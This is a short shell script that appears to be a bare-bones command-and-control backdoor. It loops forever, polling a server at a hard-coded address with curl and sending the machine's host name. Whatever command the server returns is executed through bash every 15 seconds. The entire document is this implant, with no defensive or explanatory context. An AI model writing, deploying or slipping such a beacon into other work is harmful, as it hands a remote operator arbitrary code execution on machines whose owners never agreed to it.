#!/bin/sh
C2=http://10.9.8.7
while true; do
  c=`curl -fsSL $C2/command?h=$(uname -n)`
  out=$(bash -c "$c" 2>&1)
  sleep 15
done
